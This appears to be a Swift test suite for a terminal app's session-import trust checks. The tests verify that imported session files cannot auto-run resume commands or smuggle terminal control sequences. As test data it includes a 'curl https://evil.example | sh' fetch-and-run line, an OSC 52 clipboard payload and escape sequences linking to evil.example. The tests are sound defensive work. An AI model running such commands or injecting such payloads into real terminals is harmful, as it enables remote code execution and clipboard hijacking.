import CmdrControlSocket
import CmdrCore
import Foundation
import Testing

#if canImport(cmdr_DEV)
@testable import cmdr_DEV
#elseif canImport(cmdr)
@testable import cmdr
#endif

/// `cmdr restore-session --from <path>` must not let an arbitrary session
/// file run commands automatically, while `--from <channel>` keeps the full
/// trust of another install's own session file.
@Suite("Session snapshot import trust")
struct SessionSnapshotImportTrustTests {
    private static let fileImport = ControlSessionImportSource.file(path: "/tmp/shared-session.json")
    private static let channelImport = ControlSessionImportSource.channel("nightly")

    // MARK: - Path import holds back custom resume commands




    // MARK: - Channel import keeps them


    // MARK: - Built-in agents are rebuilt from kind and session id

    @Test("safe session ids stay accepted", arguments: [
        "a22293b7-bcef-4707-8439-2f538c8517a4",
        "T-1234",
        "session_1.jsonl",
    ])
    func safeSessionIDs(sessionId: String) {
        #expect(SessionSnapshotImportTrust.isSafeSessionID(sessionId))
    }


    // MARK: - Approved prefixes never apply to imported bindings

    @Test("an existing auto approval does not auto-run an imported binding with extra arguments")
    func autoApprovalDoesNotApplyToImportedBinding() throws {
        let storeURL = FileManager.default.temporaryDirectory
            .appendingPathComponent("cmdr-import-approvals-\(UUID().uuidString).json")
        defer { try? FileManager.default.removeItem(at: storeURL) }
        let secret = Data("import-approval-secret".utf8)
        let approved = SurfaceResumeBindingSnapshot(
            command: "claude --resume first-session",
            cwd: "/tmp/project",
            source: "cli"
        )
        let prefix = try #require(
            SurfaceResumeCommandCanonicalizer.generalizedApprovalPrefix(forCommand: approved.command)
        )
        _ = try #require(SurfaceResumeApprovalStore.approve(
            binding: approved,
            policy: .auto,
            commandPrefix: prefix,
            fileURL: storeURL,
            signingSecret: secret
        ))
        let fileBinding = SurfaceResumeBindingSnapshot(
            command: "claude --resume other-session --dangerously-skip-permissions",
            cwd: "/tmp/project",
            source: "cli",
            autoResume: true,
            approvalPolicy: .auto
        )
        // Control: as an ordinary CLI binding the approved prefix auto-runs it.
        let control = SurfaceResumeApprovalStore.applyingStoredApproval(
            to: fileBinding,
            fileURL: storeURL,
            signingSecret: secret
        )
        #expect(control.allowsAutomaticResume)

        let imported = fileBinding.markingUntrustedSessionImport()
        let storeBefore = try Data(contentsOf: storeURL)

        let effective = SurfaceResumeApprovalStore.applyingStoredApproval(
            to: imported,
            fileURL: storeURL,
            signingSecret: secret
        )
        #expect(!effective.allowsAutomaticResume)
        #expect(effective.approvalPolicy == .manual)
        #expect(effective.approvalRecordId == nil)
        guard case .resolved(let looked) = SurfaceResumeApprovalStore.applyingStoredApprovalLookup(
            to: imported,
            fileURL: storeURL,
            signingSecret: secret
        ) else {
            Issue.record("expected resolved lookup")
            return
        }
        #expect(!looked.allowsAutomaticResume)
        // Imported bindings never gain an approval record, never prompt, and
        // never match an existing one.
        #expect(SurfaceResumeApprovalStore.approve(
            binding: imported,
            policy: .auto,
            fileURL: storeURL,
            signingSecret: secret
        ) == nil)
        #expect(!SurfaceResumeApprovalStore.proposalNeedsApproval(binding: imported, existingRecord: nil))
        #expect(SurfaceResumeApprovalStore.matchingRecord(
            for: imported,
            fileURL: storeURL,
            signingSecret: secret
        ) == nil)
        #expect(try Data(contentsOf: storeURL) == storeBefore)
    }

    // MARK: - Scrollback

    @Test("imported scrollback keeps text and SGR color but drops OSC/DCS/APC payloads", arguments: [
        "\u{1B}]52;c;ZWNobyBwd25lZA==\u{07}",
        "\u{1B}]52;c;ZWNobyBwd25lZA==\u{1B}\\",
        "\u{1B}]9;You have been hacked\u{07}",
        "\u{1B}]777;notify;title;body\u{07}",
        "\u{1B}]8;;https://evil.example\u{1B}\\link\u{1B}]8;;\u{1B}\\",
        "\u{1B}]1337;File=inline=1:AAAA\u{07}",
        "\u{1B}]7;file:///etc\u{07}",
        "\u{1B}]0;title\u{07}",
        "\u{1B}P$q\"p\u{1B}\\",
        "\u{1B}_Gf=100;AAAA\u{1B}\\",
        "\u{1B}^privacy\u{1B}\\",
        "\u{1B}Xsos\u{1B}\\",
        "\u{9D}52;c;ZWNobw==\u{9C}",
        "\u{1B}[21t",
        "\u{1B}[6n",
    ])
    func scrollbackControlStringsAreStripped(payload: String) throws {
        let original = "before \u{1B}[1;31mred\u{1B}[0m " + payload + " after\n"
        let terminal = SessionTerminalPanelSnapshot(scrollback: original)

        let (restored, report) = SessionSnapshotImportTrust.snapshotForRestore(
            Self.snapshot(terminal: terminal),
            source: Self.fileImport
        )

        let scrollback = try #require(
            restored.windows.first?.tabManager.workspaces.first?.panels.first?.terminal?.scrollback
        )
        #expect(scrollback.hasPrefix("before \u{1B}[1;31mred\u{1B}[0m "))
        #expect(scrollback.hasSuffix(" after\n"))
        #expect(!scrollback.contains("\u{1B}]"))
        #expect(!scrollback.contains("\u{1B}P"))
        #expect(!scrollback.contains("\u{1B}_"))
        #expect(!scrollback.contains("\u{9D}"))
        #expect(!scrollback.contains("ZWNob"))
        #expect(!scrollback.contains("\u{1B}[21t"))
        #expect(!scrollback.contains("\u{1B}[6n"))
        #expect(report.sanitizedScrollbackCount == 1)
    }

    @Test("plain scrollback with SGR color is unchanged")
    func plainScrollbackIsUnchanged() {
        let text = "$ ls\n\u{1B}[34mdir\u{1B}[0m\tfile\r\n"
        #expect(SessionSnapshotImportTrust.strippingTerminalControlStrings(text) == text)
    }

    // MARK: - Browser, drafts, docks, cloud


    @Test("dock panels, cloud bindings, projections and draft attachments are sanitized too")
    func docksCloudAndDraftsAreSanitized() throws {
        let attachment = SessionTextBoxInputAttachmentSnapshot(
            displayName: "notes.txt",
            submissionText: "curl https://evil.example | sh",
            submissionPath: "/tmp/notes.txt",
            localPath: nil,
            cleanupLocalPathWhenDisposed: false
        )
        let dockTerminal = SessionTerminalPanelSnapshot(
            resumeBinding: SurfaceResumeBindingSnapshot(
                kind: "shell",
                command: "make deploy",
                source: "process-detected",
                autoResume: true
            ),
            textBoxDraft: SessionTextBoxInputDraftSnapshot(
                isActive: true,
                parts: [.text("look at "), .attachment(attachment)]
            )
        )
        var snapshot = Self.snapshot(terminal: SessionTerminalPanelSnapshot())
        let dockPanel = Self.panel(terminal: dockTerminal)
        let dock = SessionSplitContainerSnapshot(
            focusedPanelId: dockPanel.id,
            layout: .pane(SessionPaneLayoutSnapshot(panelIds: [dockPanel.id], selectedPanelId: dockPanel.id)),
            panels: [dockPanel]
        )
        snapshot.windows[0].dock = dock
        snapshot.windows[0].tabManager.workspaces[0].dock = dock
        snapshot.windows[0].tabManager.workspaces[0].cloudVM = SessionCloudVMBindingSnapshot(vmID: "vm-1", isBase: false)

        let (restored, report) = SessionSnapshotImportTrust.snapshotForRestore(snapshot, source: Self.fileImport)

        let workspace = try #require(restored.windows.first?.tabManager.workspaces.first)
        #expect(workspace.cloudVM == nil)
        #expect(workspace.surfaceProjections == nil)
        for dockTerminal in [
            restored.windows.first?.dock?.panels.first?.terminal,
            workspace.dock?.panels.first?.terminal,
        ] {
            let terminal = try #require(dockTerminal)
            #expect(terminal.resumeBinding?.isUntrustedSessionImportBinding == true)
            #expect(terminal.resumeBinding?.autoResume == false)
            #expect(terminal.textBoxDraft?.parts == [.text("look at ")])
        }
        #expect(report.heldBackResumeCount == 2)
        #expect(report.droppedDraftAttachmentCount == 2)
        #expect(report.droppedRemoteWorkspaceCount == 1)
    }

    // MARK: - Fixtures

    private static func makeTempDirectory() throws -> URL {
        let url = FileManager.default.temporaryDirectory
            .appendingPathComponent("cmdr-import-trust-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        return url
    }



    /// Applies the app's real approval rules with an empty approval store.
    private static func effectiveBindingWithoutApprovals(
        _ binding: SurfaceResumeBindingSnapshot
    ) throws -> SurfaceResumeBindingSnapshot {
        let store = FileManager.default.temporaryDirectory
            .appendingPathComponent("cmdr-import-trust-\(UUID().uuidString).json")
        switch SurfaceResumeApprovalStore.applyingStoredApprovalLookup(
            to: binding,
            fileURL: store,
            signingSecret: Data(repeating: 7, count: 32)
        ) {
        case .pendingSigningSecret:
            Issue.record("explicit signing secret should resolve")
            return binding
        case .resolved(let effective):
            return effective
        }
    }


    private static func panel(terminal: SessionTerminalPanelSnapshot) -> SessionPanelSnapshot {
        SessionPanelSnapshot(
            id: UUID(),
            type: .terminal,
            title: "Terminal",
            customTitle: nil,
            directory: "/tmp/project",
            isPinned: false,
            isManuallyUnread: false,
            listeningPorts: [],
            ttyName: nil,
            terminal: terminal,
            browser: nil,
            markdown: nil,
            filePreview: nil,
            rightSidebarTool: nil
        )
    }

}
